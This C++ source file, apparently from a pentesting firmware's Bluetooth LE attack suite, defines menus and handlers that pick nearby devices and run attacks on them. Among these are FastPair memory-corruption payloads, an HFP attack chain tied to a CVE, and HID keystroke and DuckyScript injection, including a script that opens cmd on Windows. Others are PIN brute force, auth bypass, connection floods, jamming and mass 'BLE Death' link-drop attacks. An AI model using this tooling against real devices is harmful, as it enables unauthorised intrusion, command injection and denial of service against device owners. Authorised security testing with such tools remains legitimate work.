String selectMultipleTargetsFromScan(const char *title, std::vector<NimBLEAddress> &targets) {
    targets.clear();

    // Multi-select used to assume a scan had already run, so calling it first
    // (BLE Death > Mass) always reported "No devices found". Scan when empty.
    if (scannerData.size() == 0 && !bleScanDevices(title)) return "";
    scannerData.getSnapshot(); // keeps the cache warm for the row renderer

    DeviceSnapshot *snapshot = scannerData.getSnapshot();
    if (!snapshot || snapshot->count == 0) {
        showErrorMessage("No devices found. Run scan first.");
        return "";
    }

    size_t deviceCount = scannerData.deviceAddresses.size();
    std::vector<bool> picked(deviceCount, false);

    // The old screen advertised "NEXT: Confirm" but no key ever confirmed, so
    // the only way out was ESC, which cleared the selection - the success path
    // was unreachable. A trailing row now does the confirming, which also keeps
    // the whole flow on the four keys every device has.
    int rowCount = (int)deviceCount + 1;
    int cursor = 0;

    BleRowDrawer row = [snapshot, &picked, &targets, deviceCount](
                           int idx, int x, int y, int w, bool sel
                       ) {
        uint16_t fg = sel ? bruceConfig.bgColor : bruceConfig.priColor;
        uint16_t bg = sel ? bruceConfig.priColor : bruceConfig.bgColor;
        const int cw = FP * LW;
        tft.setTextSize(FP);
        tft.setTextColor(fg, bg);

        if (idx >= (int)deviceCount) {
            tft.drawString("> Confirm (" + String(targets.size()) + ")", x, y, 1);
            return;
        }

        tft.drawString(picked[idx] ? "[x]" : "[ ]", x, y, 1);
        int cur = x + 4 * cw;
        int right = x + w;
        bleDrawRssi(right - 11, y, snapshot->rssi[idx], fg);
        right -= 15;

        String mac = snapshot->addresses[idx];
        String name = snapshot->names[idx];
        String tail = (mac.length() >= 5) ? mac.substring(mac.length() - 5) : mac;
        int tailW = name.equalsIgnoreCase(mac) ? 0 : tft.textWidth(tail.c_str()) + 4;
        if (right - cur < tailW + 8 * cw) tailW = 0;

        tft.drawString(bleFit(name, right - cur - tailW), cur, y, 1);
        if (tailW) {
            tft.setTextColor(sel ? bruceConfig.bgColor : bleDim(), bg);
            tft.drawRightString(tail, right, y, 1);
        }
    };

    for (;;) {
        int chosen = bleListLoop(title, rowCount, "SEL toggle  ESC cancel", row, &cursor);
        if (chosen < 0) {
            targets.clear();
            return "";
        }
        if (chosen >= (int)deviceCount) break; // confirm row

        picked[chosen] = !picked[chosen];
        if (picked[chosen]) {
            targets.push_back(
                NimBLEAddress(std::string(snapshot->addresses[chosen].c_str()), snapshot->addressTypes[chosen])
            );
        } else {
            for (auto it = targets.begin(); it != targets.end(); ++it) {
                if (it->toString() == snapshot->addresses[chosen].c_str()) {
                    targets.erase(it);
                    break;
                }
            }
        }
    }

    if (targets.empty()) return "";
    return String(targets.size()) + " targets selected";
}

//=============================================================================
// parseAddress - Fixed MAC extraction
//=============================================================================

NimBLEAddress parseAddress(const String &addressInfo, uint8_t addressType) {
    String cleanAddr = addressInfo;
    cleanAddr.trim();
    cleanAddr.toUpperCase();

    if (cleanAddr.endsWith(":0")) { cleanAddr = cleanAddr.substring(0, cleanAddr.length() - 2); }

    int start = -1;
    int colonCount = 0;
    for (int i = 0; i < cleanAddr.length(); i++) {
        char c = cleanAddr.charAt(i);
        if ((c >= '0' && c <= '9') || (c >= 'A' && c <= 'F')) {
            if (start == -1) start = i;
            if (i - start + 1 >= 17) {
                String possibleMac = cleanAddr.substring(start, start + 17);
                bool valid = true;
                for (int j = 0; j < 17; j++) {
                    if (j % 3 == 2) {
                        if (possibleMac.charAt(j) != ':') {
                            valid = false;
                            break;
                        }
                    } else {
                        char h = possibleMac.charAt(j);
                        if (!((h >= '0' && h <= '9') || (h >= 'A' && h <= 'F'))) {
                            valid = false;
                            break;
                        }
                    }
                }
                if (valid) { return NimBLEAddress(std::string(possibleMac.c_str()), addressType); }
            }
        } else if (c == ':') {
            colonCount++;
        } else {
            if (start != -1 && colonCount < 5) {
                start = -1;
                colonCount = 0;
            }
        }
    }

    for (int i = 0; i < addressInfo.length() - 17; i++) {
        String substr = addressInfo.substring(i, i + 17);
        bool valid = true;
        for (int j = 0; j < 17; j++) {
            char c = substr.charAt(j);
            if (j % 3 == 2) {
                if (c != ':') {
                    valid = false;
                    break;
                }
            } else {
                if (!((c >= '0' && c <= '9') || (c >= 'A' && c <= 'F') || (c >= 'a' && c <= 'f'))) {
                    valid = false;
                    break;
                }
            }
        }
        if (valid) {
            substr.toUpperCase();
            return NimBLEAddress(std::string(substr.c_str()), addressType);
        }
    }

    Serial.println("[WARN] Invalid MAC address format: " + addressInfo);
    return NimBLEAddress(std::string(""), addressType);
}

//=============================================================================
// Attack Functions
//=============================================================================

void runHFPVulnerabilityTest(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    HFPExploitEngine hfp;
    bool result = hfp.testCVE202536911(target);

    std::vector<String> lines;
    lines.push_back("HFP EXPOSURE TEST");
    lines.push_back("Target: " + String(target.toString().c_str()));
    lines.push_back("");
    lines.push_back("HFP service: " + String(result ? "EXPOSED" : "NOT FOUND"));
    lines.push_back("CVE-2025-36911: not tested");
    lines.push_back("");
    if (result) {
        lines.push_back("Exposure only; no payload");
        lines.push_back("was accepted or proven");
    } else {
        lines.push_back("No HFP service, CVE");
        lines.push_back("cannot be evaluated");
    }

    cleanup.disable();
    showDeviceInfoScreen("HFP TEST", lines, result ? TFT_ORANGE : TFT_GREEN, TFT_WHITE);
}

void runHFPAttackChain(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("Execute HFP attack chain?")) return;

    HFPExploitEngine hfp;
    bool result = hfp.executeHFPAttackChain(target);

    if (result) {
        showAttackResult(true, "HFP connection established");
    } else {
        showAttackResult(false, "HFP attack chain failed");
    }
    cleanup.disable();
}

void runSmartHFPPivot(NimBLEAddress target, const String &deviceName, int rssi) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    runHFPHIDPivotAttack(target);
    cleanup.disable();
}

void runFastPairScan(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    FastPairExploitEngine fpEngine;
    auto devices = fpEngine.scanForFastPairDevices(10);

    std::vector<String> lines;
    lines.push_back("FASTPAIR DEVICES FOUND");
    lines.push_back("Total: " + String(devices.size()));
    lines.push_back("");

    for (int i = 0; i < std::min(5, (int)devices.size()); i++) {
        lines.push_back(String(i + 1) + ". " + devices[i].name + " | " + devices[i].deviceType);
    }
    if (devices.size() > 5) { lines.push_back("... and " + String(devices.size() - 5) + " more"); }

    cleanup.disable();
    showDeviceInfoScreen("FASTPAIR SCAN", lines, TFT_BLUE, TFT_WHITE);
}

void runFastPairVulnerabilityTest(NimBLEAddress target) {
    FastPairExploitEngine fpEngine;
    fpEngine.testVulnerability(target);
}

void runFastPairMemoryCorruption(NimBLEAddress target) {
    FastPairExploitEngine fpEngine;
    fpEngine.exploitFastPairConnection(target, FP_EXPLOIT_MEMORY_CORRUPTION);
}

void runFastPairStateConfusion(NimBLEAddress target) {
    FastPairExploitEngine fpEngine;
    fpEngine.exploitFastPairConnection(target, FP_EXPLOIT_STATE_CONFUSION);
}

void runFastPairCryptoOverflow(NimBLEAddress target) {
    FastPairExploitEngine fpEngine;
    fpEngine.exploitFastPairConnection(target, FP_EXPLOIT_CRYPTO_OVERFLOW);
}

void runFastPairPopupSpam(NimBLEAddress target, FastPairPopupType type) {
    FastPairExploitEngine fpEngine;
    fpEngine.spamFastPairPopups(type, 50);
}

void runFastPairAllExploits(NimBLEAddress target) {
    FastPairExploitEngine fpEngine;
    fpEngine.exploitFastPairConnection(target, FP_EXPLOIT_ALL);
}

void runFastPairHIDChain(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("FastPair → HID chain attack...", TFT_CYAN);

    FastPairExploitEngine fpEngine;
    bool fpSuccess = fpEngine.testVulnerability(target);

    if (fpSuccess) {
        showAttackProgress("FastPair link lost. Proceeding to HID...", TFT_GREEN);
        HIDDuckyService ducky;
        String script = "GUI r\nDELAY 500\nSTRING cmd\nDELAY 300\nENTER";
        ducky.injectDuckyScript(target, script);
    } else {
        showAttackResult(false, "No FastPair crash signal");
    }
    cleanup.disable();
}

void runHIDConnectionExploit(NimBLEAddress target) {
    HIDExploitEngine hid;
    hid.forceHIDConnection(target, "Unknown HID Device", -60);
}

void runAdvancedDuckyInjection(NimBLEAddress target) {
    String script = getScriptFromUser();
    if (!script.isEmpty()) {
        HIDDuckyService ducky;
        ducky.forceInjectDuckyScript(target, script, "", 0);
    }
}

void runHIDVulnerabilityTest(NimBLEAddress target) {
    HIDExploitEngine hid;
    bool result = hid.testHIDVulnerability(target);

    std::vector<String> lines;
    lines.push_back("HID EXPOSURE TEST");
    lines.push_back("Target: " + String(target.toString().c_str()));
    lines.push_back("");
    lines.push_back("HID service writable: " + String(result ? "YES" : "NO"));

    showDeviceInfoScreen("HID TEST", lines, result ? TFT_ORANGE : TFT_WHITE, TFT_BLACK);
}

void runVulnerabilityScan(NimBLEAddress target) {
    VulnerabilityScanner scanner;
    scanner.scanDevice(target);
}

void runForceHIDInjection(NimBLEAddress target) {
    HIDDuckyService ducky;
    String script = getScriptFromUser();
    if (!script.isEmpty()) { ducky.forceInjectDuckyScript(target, script, "", 0); }
}

void runJamConnectAttack(NimBLEAddress target) {
    MultiConnectionAttack multi;
    multi.jamAndConnect(target);
}

void runMultiTargetAttack() {
    std::vector<NimBLEAddress> targets;
    String result = selectMultipleTargetsFromScan("SELECT TARGETS", targets);
    if (result.isEmpty() && targets.empty()) return;

    if (targets.size() > 0) {
        const char *options[] = {"Connection Flood", "Advertising Spam"};
        int choice = showSubMenu("Multi-Target Attack", options, 2);

        MultiConnectionAttack multi;
        if (choice == 0) multi.connectionFlood(targets);
        else if (choice == 1) multi.advertisingSpam(targets);
    }
}

void showAttackMenuWithTarget(NimBLEAddress target) { executeAttackWithTargetScan(0); }

void executeSelectedAttack(int attackIndex, NimBLEAddress target) {
    executeAttackWithTargetScan(attackIndex);
}

void runWhisperPairAttack(NimBLEAddress target) {
    WhisperPairExploit whisper;
    whisper.execute(target);
}

void runAdvancedExploit(NimBLEAddress target) {
    WhisperPairExploit whisper;
    whisper.executeAdvanced(target, 0);
}

void runAudioStackCrash(NimBLEAddress target) {
    AudioAttackService audio;
    audio.crashAudioStack(target);
}

void runMediaCommandHijack(NimBLEAddress target) {
    AudioAttackService audio;
    audio.injectMediaCommands(target);
}

void runHIDInjection(NimBLEAddress target) {
    HIDAttackServiceClass hid;
    hid.injectKeystrokes(target);
}

void runDuckyScriptAttack(NimBLEAddress target) {
    HIDDuckyService ducky;
    String script = getScriptFromUser();
    if (!script.isEmpty()) { ducky.injectDuckyScript(target, script); }
}

void runPINBruteForce(NimBLEAddress target) {
    PairingAttackServiceClass pairing;
    pairing.bruteForcePIN(target);
}

void runConnectionFlood(NimBLEAddress target) {
    DoSAttackServiceClass dos;
    dos.connectionFlood(target);
}

void runAdvertisingSpam(NimBLEAddress target) {
    DoSAttackServiceClass dos;
    dos.advertisingSpam(target);
}

//=============================================================================
// Menu System
//=============================================================================

static bool welcomeShown = false;

void showWelcomeScreen() {
    // The suite used to block for two seconds on a splash carrying its own
    // hardcoded version number. Nothing else in Bruce does that, so the menu
    // now opens straight away.
    welcomeShown = true;
}

//=============================================================================
// BleSuiteMenu - FIXED: Init ONCE at entry
//=============================================================================

//=============================================================================
// BLE Death Attack menu
//=============================================================================

void showBleDeathMenu() {
    const int ITEMS = 6;
    const char *items[] = {
        "Sweep (block discovery)",
        "Link Drop (one target)",
        "Flood (one target)",
        "Mass (all scanned)",
        "Block (keep it down)",
        "Back"
    };

    // Duration is part of the attack: a 3 s sweep does nothing visible, a 60 s
    // flood is a battery drain. Let the operator pick instead of hardcoding.
    const int DURATIONS = 4;
    const char *durationLabels[] = {"10 seconds", "20 seconds", "30 seconds", "60 seconds"};
    const unsigned long durationValues[] = {10000UL, 20000UL, 30000UL, 60000UL};

    int selected = 0;
    while (true) {
        int choice = bleListLoop("BLE Death Attack", ITEMS, "SEL run  ESC back", bleTextRow(items), &selected);
        if (choice < 0 || choice == ITEMS - 1) return;

        bool jammer = bleDeathHasJammer();
        if (choice == 0 && !jammer) {
            showAttackResult(false, "NRF24 module not detected");
            continue;
        }

        const char *warning = choice == 0   ? "Sweep 2.4GHz advertising channels?"
                              : choice == 1 ? "Drop links to a selected device?"
                              : choice == 2 ? "Flood a selected device?"
                              : choice == 3 ? "Mass attack every scanned device?"
                                            : "Keep a device blocked for the whole run?";
        if (!confirmAttack(warning)) continue;

        int durIdx = bleListLoop(
            "Duration", DURATIONS, "SEL start  ESC back", bleTextRow(durationLabels)
        );
        if (durIdx < 0) continue;

        bleDeathRunInteractive((BleDeathMode)choice, durationValues[durIdx]);
    }
}

//=============================================================================

void BleSuiteMenu() {
    BLEStateManager::initBLE("Bruce-BLESuite", ESP_PWR_LVL_P9);

    // Clear data when entering the menu
    scannerData.clear();
    g_selectedDevice.address = "";
    g_selectedDevice.name = "";
    g_selectedDevice.addressType = BLE_ADDR_PUBLIC;

    showWelcomeScreen();

    const int MENU_ITEMS = 12;
    const char *menuItems[] = {
        "Quick Vulnerability Scan",
        "Deep Device Profiling",
        "FastPair Attack Suite",
        "HFP (Hands-Free) Suite",
        "Audio Suite",
        "HID Attack Suite",
        "Memory Corruption Suite",
        "DoS Attacks",
        "Payload Delivery",
        "Testing Tools",
        "Universal Attack Chain",
        "BLE Sniffer"
    };

    int selected = 0;

    while (true) {
        int choice =
            bleListLoop("BLE Suite", MENU_ITEMS, "SEL run  ESC back", bleTextRow(menuItems), &selected);

        if (choice < 0) {
            // Clear data when exiting the menu
            if (g_pBLEScan) {
                g_pBLEScan->stop();
                g_pBLEScan->clearResults();
                g_bleScanActive = false;
            }
            scannerData.clear();
            g_selectedDevice.address = "";
            g_selectedDevice.name = "";
            g_selectedDevice.addressType = BLE_ADDR_PUBLIC;

            // Deinit BLE stack when exiting the suite
            BLEStateManager::deinitBLE(true);
            return;
        }

        if (choice == MENU_ITEMS - 1) BLE_Sniffer();
        else executeAttackWithTargetScan(choice);
    }
}

//=============================================================================
// Attack Execution with Target Selection
//=============================================================================

const char *getScanTitle(int attackIndex) {
    switch (attackIndex) {
        case 0: return "SELECT TARGET";
        case 1: return "SELECT TARGET TO PROFILE";
        case 2: return "SELECT FASTPAIR DEVICE";
        case 3: return "SELECT HFP DEVICE";
        case 4: return "SELECT AUDIO DEVICE";
        case 5: return "SELECT HID DEVICE";
        case 6: return "SELECT TARGET FOR MEMORY TESTS";
        case 7: return "SELECT DOS TARGET";
        case 8: return "SELECT PAYLOAD TARGET";
        case 9: return "SELECT TEST TARGET";
        case 10: return "SELECT UNIVERSAL TARGET";
        default: return "SELECT TARGET";
    }
}

void executeAttackWithTargetScan(int attackIndex) {
    // FIX: Ensure BLE is initialized for the attack
    BLEStateManager::initBLE("Bruce-Attack", ESP_PWR_LVL_P9);

    String targetInfo = selectTargetFromScan(getScanTitle(attackIndex));
    if (targetInfo.isEmpty()) return;

    // Preserve the address type captured during the scan. Forcing PUBLIC here
    // made every random/resolvable-address device fail to connect.
    NimBLEAddress target = NimBLEAddress(std::string(targetInfo.c_str()), g_selectedDevice.addressType);
    if (target.isNull()) target = parseAddress(targetInfo, g_selectedDevice.addressType);
    if (!confirmAttack(target.toString().c_str())) return;

    SelectedDevice deviceInfo = g_selectedDevice;

    switch (attackIndex) {
        case 0: runQuickTest(target, deviceInfo); break;
        case 1: runDeviceProfiling(target, deviceInfo); break;
        case 2: showFastPairSubMenu(target, deviceInfo); break;
        case 3: showHFPSubMenu(target, deviceInfo); break;
        case 4: showAudioSubMenu(target, deviceInfo); break;
        case 5: showHIDSubMenu(target, deviceInfo); break;
        case 6: showMemorySubMenu(target, deviceInfo); break;
        case 7: showDoSSubMenu(target, deviceInfo); break;
        case 8: showPayloadSubMenu(target, deviceInfo); break;
        case 9: showTestingSubMenu(target, deviceInfo); break;
        case 10: runUniversalAttack(target, deviceInfo); break;
    }

    if (g_pBLEScan) {
        g_pBLEScan->stop();
        g_pBLEScan->clearResults();
        g_bleScanActive = false;
    }
    delay(100);
}

//=============================================================================
// Submenu Display
//=============================================================================

int showSubMenu(const char *title, const char *options[], int optionCount) {
    // Carry the chosen target into the hint line so the submenus stop hiding
    // which device the attack is aimed at.
    String hint = g_selectedDevice.address.isEmpty()
                      ? String("SEL run  ESC back")
                      : ("> " + (g_selectedDevice.name.length() ? g_selectedDevice.name
                                                                : g_selectedDevice.address));
    return bleListLoop(title, optionCount, hint, bleTextRow(options));
}

//=============================================================================
// Attack Submenus
//=============================================================================

void showFastPairSubMenu(NimBLEAddress target, SelectedDevice deviceInfo) {
    const char *options[] = {
        "Quick Vulnerability Test",
        "Memory Corruption Attack",
        "State Confusion Attack",
        "Crypto Overflow Attack",
        "Handshake Fault Attack",
        "Rapid Connection Attack",
        "Popup Spam",
        "Run All Exploits",
        "Smart Exploit (Auto Samsung)"
    };

    int choice = showSubMenu("FastPair Attacks", options, 9);
    if (choice == -1) return;

    FastPairExploitEngine fpEngine;

    if (choice == 8) {
        if (!fpEngine.smartExploit(target)) showAttackResult(false, "FastPair payload failed");
        return;
    }

    if (choice == 6) {
        const char *popupOptions[] = {"Regular", "Fun", "Prank", "Custom"};
        int popupChoice = showSubMenu("Popup Type", popupOptions, 4);
        if (popupChoice == -1) return;
        fpEngine.spamFastPairPopups((FastPairPopupType)popupChoice, 100);
        showAttackResult(true, "Popup spam finished");
        return;
    }

    if (choice == 0) {
        fpEngine.testVulnerability(target);
        return;
    }

    // Rapid connection tears the stack down and reconnects internally. It must
    // run on its own; holding a client across that call would leave a dangling
    // pointer.
    if (choice == 5) {
        bool ok = fpEngine.executeRapidConnection(target, nullptr);
        showAttackResult(ok, ok ? "Rapid connections completed" : "No connection established");
        return;
    }

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) {
        showAttackResult(false, "Connect failed");
        return;
    }

    NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0xFE2C));
    NimBLERemoteCharacteristic *pKbpChar = nullptr;
    if (pService) {
        WhisperPairExploit whisper;
        pKbpChar = whisper.findKBPCharacteristic(pService);
    }
    if (!pKbpChar) {
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        showAttackResult(false, "No writable FastPair characteristic");
        return;
    }

    bool delivered = false;
    switch (choice) {
        case 1: delivered = fpEngine.executeMemoryCorruption(pKbpChar); break;
        case 2: delivered = fpEngine.executeStateConfusion(pKbpChar); break;
        case 3: delivered = fpEngine.executeCryptoOverflow(pKbpChar); break;
        case 4: delivered = fpEngine.executeHandshakeFault(pKbpChar); break;
        case 7:
            delivered = fpEngine.executeMemoryCorruption(pKbpChar);
            delay(200);
            delivered |= fpEngine.executeStateConfusion(pKbpChar);
            delay(200);
            delivered |= fpEngine.executeCryptoOverflow(pKbpChar);
            delay(200);
            delivered |= fpEngine.executeHandshakeFault(pKbpChar);
            break;
    }

    bool stillConnected = pClient->isConnected();
    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);

    if (choice == 7) {
        bool rapid = fpEngine.executeRapidConnection(target, nullptr);
        delivered |= rapid;
    }

    if (!delivered) showAttackResult(false, "Payload rejected by target");
    else if (!stillConnected) showAttackResult(true, "Payload delivered; target disconnected");
    else showAttackResult(false, "Payload delivered; target survived");
}

void showHFPSubMenu(NimBLEAddress target, SelectedDevice deviceInfo) {
    const char *options[] = {
        "Test Vulnerability (CVE)", "Establish HFP Connection", "Full HFP Attack Chain", "HFP → HID Pivot"
    };

    int choice = showSubMenu("HFP Attacks", options, 4);
    if (choice == -1) return;

    HFPExploitEngine hfp;

    switch (choice) {
        case 0: hfp.testCVE202536911(target); break;
        case 1: hfp.establishHFPConnection(target); break;
        case 2: hfp.executeHFPAttackChain(target); break;
        case 3: runHFPHIDPivotAttack(target); break;
    }
}

void showAudioSubMenu(NimBLEAddress target, SelectedDevice deviceInfo) {
    const char *options[] = {
        "AVRCP Media Control", "Audio Stack Crash", "Telephony Alert Test", "Run All Audio Tests"
    };

    int choice = showSubMenu("Audio Attacks", options, 4);
    if (choice == -1) return;

    AudioAttackService audio;

    String connectionMethod = "";
    NimBLEClient *pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (!pClient) {
        showAttackResult(false, "Failed to connect");
        return;
    }

    BLEStateManager::registerClient(pClient);

    switch (choice) {
        case 0: {
            NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0x110E));
            if (pService) audio.attackAVRCP(pService);
            break;
        }
        case 1: audio.crashAudioStack(target); break;
        case 2: {
            NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0x1124));
            if (pService) audio.attackTelephony(pService);
            break;
        }
        case 3: audio.findAndAttackAudioServices(pClient); break;
    }

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
}

void showHIDSubMenu(NimBLEAddress target, SelectedDevice deviceInfo) {
    const char *options[] = {
        "Test HID Vulnerability",
        "Force HID Connection",
        "Basic Keystrokes",
        "DuckyScript Injection",
        "OS-Specific Exploits",
        "Run All HID Attacks"
    };

    int choice = showSubMenu("HID Attacks", options, 6);
    if (choice == -1) return;

    HIDExploitEngine hid;
    HIDDuckyService ducky;

    switch (choice) {
        case 0: hid.testHIDVulnerability(target); break;
        case 1: hid.forceHIDConnection(target, deviceInfo.name, deviceInfo.rssi); break;
        case 2: HIDAttackServiceClass().injectKeystrokes(target); break;
        case 3: {
            String script = getScriptFromUser();
            if (!script.isEmpty()) ducky.injectDuckyScript(target, script);
            break;
        }
        case 4: {
            HIDDeviceProfile profile = hid.analyzeHIDDevice(target, deviceInfo.name, deviceInfo.rssi);
            if (profile.isAppleDevice) hid.tryAppleMagicSpoof(target, profile);
            else if (profile.isWindowsDevice) hid.tryWindowsHIDBypass(target, profile);
            else if (profile.isAndroidDevice) hid.tryAndroidJustWorks(target, profile);
            break;
        }
        case 5:
            hid.testHIDVulnerability(target);
            hid.forceHIDConnection(target, deviceInfo.name, deviceInfo.rssi);
            HIDAttackServiceClass().injectKeystrokes(target);
            break;
    }
}

void showMemorySubMenu(NimBLEAddress target, SelectedDevice deviceInfo) {
    const char *options[] = {
        "FastPair Memory Corruption",
        "FastPair State Confusion",
        "FastPair Crypto Overflow",
        "FastPair Handshake Fault",
        "FastPair Rapid Connection",
        "Run All FastPair Attacks"
    };

    int choice = showSubMenu("Memory Corruption", options, 6);
    if (choice == -1) return;

    FastPairExploitEngine fpEngine;

    NimBLEClient *pClient = nullptr;
    NimBLERemoteCharacteristic *pKbpChar = nullptr;

    String connectionMethod = "";
    pClient = attemptConnectionWithStrategies(target, connectionMethod);
    if (pClient) {
        BLEStateManager::registerClient(pClient);
        NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0xFE2C));
        if (pService) {
            WhisperPairExploit whisper;
            pKbpChar = whisper.findKBPCharacteristic(pService);
        }
    }

    if (!pKbpChar) {
        showAttackResult(false, "No FastPair service found");
        if (pClient) {
            pClient->disconnect();
            BLEStateManager::unregisterClient(pClient);
            NimBLEDevice::deleteClient(pClient);
        }
        return;
    }

    switch (choice) {
        case 0: fpEngine.executeMemoryCorruption(pKbpChar); break;
        case 1: fpEngine.executeStateConfusion(pKbpChar); break;
        case 2: fpEngine.executeCryptoOverflow(pKbpChar); break;
        case 3: fpEngine.executeHandshakeFault(pKbpChar); break;
        case 4: fpEngine.executeRapidConnection(target, pKbpChar); break;
        case 5:
            fpEngine.executeMemoryCorruption(pKbpChar);
            delay(200);
            fpEngine.executeStateConfusion(pKbpChar);
            delay(200);
            fpEngine.executeCryptoOverflow(pKbpChar);
            delay(200);
            fpEngine.executeHandshakeFault(pKbpChar);
            delay(200);
            fpEngine.executeRapidConnection(target, pKbpChar);
            break;
    }

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
}

void showDoSSubMenu(NimBLEAddress target, SelectedDevice deviceInfo) {
    const char *options[] = {
        "Connection Flood", "Advertising Spam", "Jam & Connect (NRF24)", "Protocol Fuzzer"
    };

    int choice = showSubMenu("DoS Attacks", options, 4);
    if (choice == -1) return;

    DoSAttackServiceClass dos;
    MultiConnectionAttack multi;

    switch (choice) {
        case 0: dos.connectionFlood(target); break;
        case 1: dos.advertisingSpam(target); break;
        case 2: multi.jamAndConnect(target); break;
        case 3: runProtocolFuzzer(target); break;
    }
}

void showPayloadSubMenu(NimBLEAddress target, SelectedDevice deviceInfo) {
    const char *options[] = {"DuckyScript Injection", "PIN Brute Force", "Auth Bypass Suite"};

    int choice = showSubMenu("Payload Delivery", options, 3);
    if (choice == -1) return;

    switch (choice) {
        case 0: {
            String script = getScriptFromUser();
            if (!script.isEmpty()) HIDDuckyService().injectDuckyScript(target, script);
            break;
        }
        case 1: PairingAttackServiceClass().bruteForcePIN(target); break;
        case 2: AuthBypassEngine().exploitAuthBypass(target); break;
    }
}

void showTestingSubMenu(NimBLEAddress target, SelectedDevice deviceInfo) {
    const char *options[] = {
        "Write Access Test", "Audio Control Test", "Protocol Fuzzer", "HID Service Test"
    };

    int choice = showSubMenu("Testing Tools", options, 4);
    if (choice == -1) return;

    switch (choice) {
        case 0: runWriteAccessTest(target); break;
        case 1: runAudioControlTest(target); break;
        case 2: runProtocolFuzzer(target); break;
        case 3: runHIDTest(target); break;
    }
}

//=============================================================================
// Attack Functions - Updated to use SelectedDevice
//=============================================================================

void runUniversalAttack(NimBLEAddress target, SelectedDevice deviceInfo) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("Execute universal attack chain (HFP + HID + FastPair)?")) return;

    std::vector<String> lines = {
        "UNIVERSAL ATTACK CHAIN",
        "Device: " + deviceInfo.name,
        "HFP: " + String(deviceInfo.hasHFP ? "YES" : "NO"),
        "FastPair: " + String(deviceInfo.hasFastPair ? "YES" : "NO")
    };

    bool hfpSuccess = false, fpSuccess = false, hidSuccess = false;

    if (deviceInfo.hasHFP) {
        showAttackProgress("Phase 1: Testing HFP vulnerability...", TFT_CYAN);
        HFPExploitEngine hfp;
        hfpSuccess = hfp.executeHFPAttackChain(target);
        lines.push_back("HFP: " + String(hfpSuccess ? "connected (exposure)" : "no service"));

        if (hfpSuccess) {
            showAttackProgress("HFP reachable. Phase 2: HID injection...", TFT_GREEN);
            HIDAttackServiceClass hidAttack;
            hidSuccess = hidAttack.injectKeystrokes(target);
            lines.push_back("HID writes: " + String(hidSuccess ? "accepted" : "rejected"));
        }
    }

    if (deviceInfo.hasFastPair && (!hfpSuccess || !hidSuccess)) {
        showAttackProgress("Phase 3: Testing FastPair vulnerability...", TFT_BLUE);
        FastPairExploitEngine fpEngine;
        fpSuccess = fpEngine.testVulnerability(target);
        lines.push_back("FastPair: " + String(fpSuccess ? "link lost (possible)" : "no crash signal"));
    }

    lines.push_back("");
    lines.push_back("Attack chain completed");
    cleanup.disable();

    // A green screen only when the target accepted HID writes; an exposed
    // service or a lost link is reported as exposure, never as success.
    if (hidSuccess) {
        showDeviceInfoScreen("PAYLOAD WRITTEN", lines, TFT_GREEN, TFT_BLACK);
    } else if (hfpSuccess || fpSuccess) {
        showDeviceInfoScreen("EXPOSURE ONLY", lines, TFT_ORANGE, TFT_BLACK);
    } else {
        showDeviceInfoScreen("NO EFFECT", lines, TFT_RED, TFT_WHITE);
    }
}

void runQuickTest(NimBLEAddress target, SelectedDevice deviceInfo) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Quick testing (HFP + FastPair)...", TFT_WHITE);

    std::vector<String> results;

    if (deviceInfo.hasHFP) {
        HFPExploitEngine hfp;
        bool hfpExposed = hfp.testCVE202536911(target);
        results.push_back("HFP service: " + String(hfpExposed ? "EXPOSED" : "NOT FOUND"));
    } else {
        results.push_back("HFP: Not detected");
    }

    FastPairExploitEngine fpEngine;
    bool fpVulnerable = fpEngine.testVulnerability(target);
    results.push_back("FastPair: " + String(fpVulnerable ? "link lost (possible)" : "no crash signal"));

    std::vector<String> lines;
    lines.push_back("QUICK EXPOSURE TEST");
    lines.push_back("Target: " + String(target.toString().c_str()));
    for (auto &result : results) lines.push_back(result);
    lines.push_back("");
    lines.push_back("Test completed");

    cleanup.disable();

    if (deviceInfo.hasHFP && results[0].indexOf("EXPOSED") != -1) {
        lines.push_back("Try HFP-based attacks first!");
        showDeviceInfoScreen("HFP EXPOSED", lines, TFT_ORANGE, TFT_BLACK);
    } else if (fpVulnerable) {
        showDeviceInfoScreen("POSSIBLE CRASH", lines, TFT_ORANGE, TFT_WHITE);
    } else {
        showDeviceInfoScreen("NO SIGNAL", lines, TFT_WHITE, TFT_BLACK);
    }
}

void runDeviceProfiling(NimBLEAddress target, SelectedDevice deviceInfo) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("Profile device services?")) return;
    showAttackProgress("Profiling device...", TFT_WHITE);

    BLEAttackManager bleManager;
    DeviceProfile profile = bleManager.profileDevice(target);

    std::vector<String> lines;
    lines.push_back("DEVICE PROFILE REPORT");
    lines.push_back("Address: " + profile.address);
    lines.push_back("Connected: " + String(profile.connected ? "YES" : "NO"));

    if (profile.connected) {
        lines.push_back("Services found: " + String(profile.services.size()));
        lines.push_back("FastPair: " + String(profile.hasFastPair ? "YES" : "NO"));
        lines.push_back("AVRCP: " + String(profile.hasAVRCP ? "YES" : "NO"));
        lines.push_back("HID: " + String(profile.hasHID ? "YES" : "NO"));
        lines.push_back("Battery: " + String(profile.hasBattery ? "YES" : "NO"));
